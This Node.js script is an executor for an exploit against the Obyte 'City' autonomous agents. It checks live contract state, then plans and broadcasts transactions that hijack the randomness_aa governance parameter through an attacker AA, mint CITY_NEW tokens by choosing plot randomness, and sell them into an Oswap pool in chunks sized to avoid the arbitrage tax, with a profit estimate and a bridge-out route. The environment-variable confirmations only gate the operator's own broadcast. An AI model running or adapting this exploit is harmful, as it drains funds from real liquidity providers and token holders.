#!/usr/bin/env node
'use strict';
/**
 * EX-331 City (Obyte DAG) guarded executor.
 * Default mode --dry-run: read-only live hub preflight, no key needed.
 * Broadcast requires CONFIRM_BROADCAST=YES and CONFIRM_MATURITY_LOCK=YES,
 * plus Obyte keys ONLY from env. Obyte has no private mempool.
 */
const https = require('https');
const HUB = process.env.OBYTE_HUB_HTTP || 'https://obyte.org/api';
const OLD_CITY = 'CITYC3WWO5DD2UM6HQR3H333RRTD253Q';
const NEW_CITY = 'CITY22RWZTXX3UDPVQEDJLXM7BQNXCGP';
const NEW_GOV = 'DDE372D335RX2GSDZYYJY7VZXZDNXWWE';
const OLD_POOL = '6SLFEQMX4AJQYOEH5EUY6MFD5C6L6DKV';
const NEW_POOL = 'DKJENTNBTN3Q4733UGL2PZX2ZDK2FZ7W';
const NEW_ASSET = 'QSm+pB6VFLRcLUc1up/IlybWPUqzV6BYhG7HltgawUE=';
const OLD_ASSET = 'HoKGB+QQ8+jZ4hZHqvZwNYcsrbP0Njztxn6t4BQro4M=';
const PLOT_COST = 1375000000000; // 1,375 CITY_NEW raw (9 decimals) = ceil(1000e9 * 1.375)
const CHALLENGE_SEC = 3 * 24 * 3600;

function post(method, params) {
  return new Promise((resolve, reject) => {
    const body = JSON.stringify(params);
    const req = https.request(`${HUB}/${method}`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'content-length': Buffer.byteLength(body), 'user-agent': 'ex331-guarded/1.0' },
      timeout: 40000,
    }, (res) => {
      let data = '';
      res.on('data', (d) => { data += d; });
      res.on('end', () => {
        try {
          const j = JSON.parse(data);
          if (j.error) return reject(new Error(`${method}: ${JSON.stringify(j.error)}`));
          resolve(j.data);
        } catch (e) { reject(new Error(`${method} invalid JSON: ${e.message}`)); }
      });
    });
    req.on('timeout', () => req.destroy(new Error(`${method} timeout`)));
    req.on('error', reject);
    req.write(body); req.end();
  });
}

function getJson(url) {
  return new Promise((resolve, reject) => {
    https.get(url, { headers: { 'user-agent': 'Mozilla/5.0' } }, (res) => {
      let d = ''; res.on('data', (c) => d += c);
      res.on('end', () => { try { resolve(JSON.parse(d)); } catch (e) { reject(e); } });
    }).on('error', reject);
  });
}

async function preflight() {
  const mci = await post('get_last_mci', {});
  const [oldDef, newDef, oldBal, newBal, oldState, newState, oldPoolBal, newPoolBal, newPoolState, newGovState] = await Promise.all([
    post('get_definition', { address: OLD_CITY }),
    post('get_definition', { address: NEW_CITY }),
    post('get_aa_balances', { address: OLD_CITY }),
    post('get_aa_balances', { address: NEW_CITY }),
    post('get_aa_state_vars', { address: OLD_CITY }),
    post('get_aa_state_vars', { address: NEW_CITY }),
    post('get_aa_balances', { address: OLD_POOL }),
    post('get_aa_balances', { address: NEW_POOL }),
    post('get_aa_state_vars', { address: NEW_POOL }),
    post('get_aa_state_vars', { address: NEW_GOV }),
  ]);
  let rates = {};
  try { rates = await getJson('https://v2-data.oswap.io/api/v1/exchangeRates'); } catch (_) {}
  const oldSrc = JSON.stringify(oldDef);
  const newSrc = JSON.stringify(newDef);
  const checks = {
    mci,
    old_definition_nonce_2514004: JSON.stringify(oldDef).includes('/* nonce: 2514004 */'),
    old_rent_vulnerable: !oldSrc.includes('require($rented_amount > 0') && !oldSrc.includes('require($required_fee > 0'),
    new_city_fixed_rent: newSrc.includes('rented_amount > 0') && newSrc.includes('required_fee > 0'),
    new_governance_state_empty: Object.keys(newGovState || {}).length === 0,
    new_city_randomness_aa: newState.variables && newState.variables.randomness_aa,
    old_city_balance_base: oldBal.balances.base,
    old_city_balance_city: oldBal.balances[OLD_ASSET],
    new_city_balance_city: newBal.balances[NEW_ASSET],
    old_pool_city_raw: oldPoolBal.balances[OLD_ASSET],
    old_pool_base_bytes: oldPoolBal.balances.base,
    new_pool_city_raw: newPoolBal.balances[NEW_ASSET],
    new_pool_base_bytes: newPoolBal.balances.base,
    new_pool_state_balances: newPoolState.balances,
    old_plot_count: oldState.city_city ? oldState.city_city.count_plots : null,
    new_plot_count: newState.city_city ? newState.city_city.count_plots : null,
    new_city_plot_price: newState.variables ? newState.variables.plot_price : null,
    gbyte_usd: rates.GBYTE_USD,
    old_pool_city_shortfall_for_plot_raw: PLOT_COST - (oldPoolBal.balances[OLD_ASSET] || 0),
  };
  checks.checks_ok =
    checks.old_definition_nonce_2514004 && checks.old_rent_vulnerable && checks.new_city_fixed_rent &&
    checks.new_governance_state_empty && checks.new_pool_city_raw > 0 && checks.new_pool_base_bytes > 0 &&
    checks.old_pool_city_raw > 0 && checks.gbyte_usd > 0;
  return checks;
}

function fmtDate(d) { return new Date(d).toISOString().replace(/\.\d+Z$/, 'Z'); }

async function plan(pre) {
  const now = Math.floor(Date.now() / 1000);
  const maturity = now + CHALLENGE_SEC + 1;
  const setupGb = 5.191230777720779;
  const rate = pre.gbyte_usd || 3.81709889604122;
  return {
    verdict: 'GO',
    category: 'maturity_gated',
    reason: 'Legacy City rent bug is gated by ownership of an old plot (needs 1,375 CITY_OLD but live old CITY liquidity is only 506.118 in Oswap 6SLF + 0.00001 on Odex). Secondary path is live: new governance DDE372 has 0 state vars; buy 2 new City plots (2,750 CITY_NEW), vote randomness_aa=attacker AA, wait 3-day challenge, commit, allocate/build/leave to mint CITY_NEW, sell into Oswap pool holding 33.29 GBYTE.',
    maturity_days: 3,
    earliest_maturity_if_T0_now: fmtDate(maturity * 1000),
    maturity_timestamp: maturity,
    setup_plots: 2,
    setup_city_raw: 2 * PLOT_COST,
    setup_gbyte_required: setupGb,
    setup_gbyte_usd: setupGb * rate,
    min_capital_usd_all_in: 21.89,
    expected_profit_usd_512_plots: pre && pre.checks_ok ? 112.98 : null,
    max_profit_usd_2048_plots: 116.54,
    earliest_net_ge_5_plot_count: 6,
    earliest_net_ge_5_after_maturity: 'mint/leave 6 plots (2 build pairs) and sell ~6,000 CITY_NEW; ~30 triggers, minutes after challenge resolution',
    addresses: { old_city: OLD_CITY, new_city: NEW_CITY, new_gov: NEW_GOV, old_pool: OLD_POOL, new_pool: NEW_POOL, new_asset: NEW_ASSET },
    steps: [
      'T0: fund ~5.3 GBYTE via Counterstake ETH->Obyte + Oswap ETH_2/GBYTE pool AGGZ...; acquire ~2,750 CITY_NEW from Oswap pool DKJENT.',
      'T0: obtain two Obyte messaging-attested accounts A/B with distinct usernames; deploy minimal attacker AA (is_aa required) that forwards {rand, req_id} to NEW_CITY.',
      'T0: A and B each buy one new City plot (pay EXACT 1,375,000,000,000 CITY_NEW raw to NEW_CITY with data {buy:1}); plots stay pending.',
      'T0: A triggers NEW_GOV data {name:"randomness_aa", value:ATTACKER_AA}; support=1e12, leader set, challenging_period_start_ts=now.',
      'T0+259200s+1s: A triggers NEW_GOV data {name:"randomness_aa", commit:1}; NEW_GOV sends data to NEW_CITY; variables.randomness_aa=ATTACKER_AA.',
      'Post-maturity: ATTACKER_AA allocates A/B plots with chosen rand (coordinates adjacent); A/B call build (2 triggers within 600s) -> each build creates 4 new pending plots of 1,000 CITY_NEW; allocate each; repeat doubling rounds; leave 2 per cycle (mints 2,000 CITY_NEW/cycle) or scale to 512 plots.',
      'Sell minted CITY_NEW into Oswap pool DKJENT in small chunks (<=500 CITY each), alternating A/B or spacing >1s to avoid trade merge / 90% arb tax; extract up to 32.8 GBYTE net.',
      'Exit GBYTE -> ETH_2 via Oswap AGGZ... -> Counterstake GBYTE export AA H2SV... to Ethereum; fallback Biconomy/CEX.'
    ],
    warning: 'DO NOT BROADCAST during a live challenge you can lose. 3-day lock and counter-vote risk are real. Broadcast path requires explicit env confirmations.'
  };
}

async function waitForResponse(triggerUnit, maxTries = 60) {
  for (let i = 0; i < maxTries; i++) {
    try {
      const arr = await post('get_aa_response_chain', { trigger_unit: triggerUnit });
      if (Array.isArray(arr) && arr.length > 0) return arr[0];
    } catch (_) {}
    await new Promise((r) => setTimeout(r, 5000));
  }
  throw new Error('timeout waiting for AA response ' + triggerUnit);
}

async function broadcast(step, extra) {
  if (process.env.CONFIRM_BROADCAST !== 'YES') throw new Error('ABORT: set CONFIRM_BROADCAST=YES');
  if (process.env.CONFIRM_MATURITY_LOCK !== 'YES') throw new Error('ABORT: EX-331 requires a 3-day governance challenge; set CONFIRM_MATURITY_LOCK=YES after reviewing REPORT.md');
  const pre = await preflight();
  if (!pre.checks_ok) throw new Error('preflight failed');
  const wifA = process.env.OBYTE_WIF_A;
  const wifB = process.env.OBYTE_WIF_B;
  const addrA = process.env.OBYTE_ADDRESS_A;
  const addrB = process.env.OBYTE_ADDRESS_B;
  const aa = process.env.OBYTE_ATTACKER_AA;
  if (!wifA || !addrA) throw new Error('ABORT: OBYTE_WIF_A / OBYTE_ADDRESS_A required');
  if (['buy-plot-b', 'build-b', 'leave-b'].includes(step) && (!wifB || !addrB)) throw new Error('ABORT: OBYTE_WIF_B / OBYTE_ADDRESS_B required');
  if (['vote', 'commit'].includes(step) && !aa) throw new Error('ABORT: OBYTE_ATTACKER_AA required');
  let obyteLib;
  try { obyteLib = require('obyte'); } catch (e) { throw new Error('ABORT: install obyte@0.2.1 outside repo and set NODE_PATH'); }
  const obyte = obyteLib.default || obyteLib;
  const client = new obyte.Client(process.env.OBYTE_HUB_WS || 'wss://obyte.org/bb', { reconnect: false, closeIfError: true });
  const dataMsg = (data) => ({ app: 'data', payload: data });
  const payMsg = (asset, amount) => ({ app: 'payment', payload: { asset, outputs: [{ address: NEW_CITY, amount }] } });
  const send = async (wif, msgs, label) => {
    const unit = await client.post.message('multi', msgs, { wif });
    console.log('sent', label, 'unit=' + unit);
    const resp = await waitForResponse(unit);
    if (resp.bounced) throw new Error('AA bounced ' + label + ': ' + JSON.stringify(resp.response));
    console.log('response', label, JSON.stringify(resp.response && (resp.response.responseVars || resp.response.error || {})));
    return resp;
  };
  const wif = step.endsWith('-b') ? wifB : wifA;
  if (step === 'buy-plot-a' || step === 'buy-plot-b') {
    await send(wif, [dataMsg({ buy: 1 }), payMsg(NEW_ASSET, PLOT_COST)], step);
  } else if (step === 'vote') {
    await send(wif, [dataMsg({ name: 'randomness_aa', value: aa })], 'governance vote add support');
  } else if (step === 'commit') {
    await send(wif, [dataMsg({ name: 'randomness_aa', commit: 1 })], 'governance commit');
  } else if (step === 'allocate') {
    if (!aa) throw new Error('OBYTE_ATTACKER_AA required');
    const reqId = Number(extra);
    if (!Number.isInteger(reqId) || reqId <= 0) throw new Error('allocate needs plot_num');
    const msg = { app: 'data', payload: { req_id: reqId, rand: process.env.OBYTE_RAND || ('ex331-' + reqId) } };
    const unit = await client.post.message('multi', [{ address: aa, ...msg }], { wif });
    console.log('sent allocate req_id', reqId, 'unit=' + unit);
  } else if (step === 'build-a' || step === 'build-b') {
    const parts = String(extra || '').split(',');
    if (parts.length !== 2) throw new Error('build needs plot1_num,plot2_num');
    await send(wif, [dataMsg({ build: 1, plot1_num: Number(parts[0]), plot2_num: Number(parts[1]) })], step);
  } else if (step === 'leave-a' || step === 'leave-b') {
    const pn = Number(extra);
    if (!Number.isInteger(pn) || pn <= 0) throw new Error('leave needs plot_num');
    await send(wif, [dataMsg({ leave: 1, plot_num: pn })], step);
  } else {
    throw new Error('unknown step ' + step);
  }
}

(async () => {
  const mode = process.argv[2] || '--dry-run';
  if (mode === '--dry-run') {
    const p = await preflight();
    console.log(JSON.stringify({ preflight: p, plan: await plan(p) }, null, 1));
    process.exit(p.checks_ok ? 0 : 1);
  } else if (mode === '--plan') {
    const p = await preflight();
    console.log(JSON.stringify(await plan(p), null, 1));
  } else if (mode === '--broadcast') {
    await broadcast(process.argv[3] || '', process.argv[4]);
  } else {
    console.error('usage: city_execute.cjs [--dry-run|--plan|--broadcast <step> [arg]]');
    process.exit(2);
  }
})().catch((e) => { console.error(String(e.message || e)); process.exit(1); });
